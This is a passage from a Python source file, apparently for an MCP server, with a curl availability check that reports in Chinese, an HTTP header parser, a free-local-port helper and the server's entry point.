        if r.returncode == 0:
            lines.append("curl: %s" % r.stdout.split("\n")[0].strip())
        else:
            lines.append("curl: 不可用")
    except FileNotFoundError:
        lines.append("curl: 未安装")

    return "\n".join(lines)


# ============================================================
# Helper
# ============================================================

def _parse_headers(text: str) -> dict:
    h = {}
    for line in text.strip().split("\n"):
        line = line.strip()
        if line and ":" in line:
            k, v = line.split(":", 1)
            h[k.strip()] = v.strip()
    return h


def _find_free_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
        s.bind(("127.0.0.1", 0))
        return s.getsockname()[1]


# ============================================================
# Entry
# ============================================================

def main():
    mcp.run()

if __name__ == "__main__":
    main()
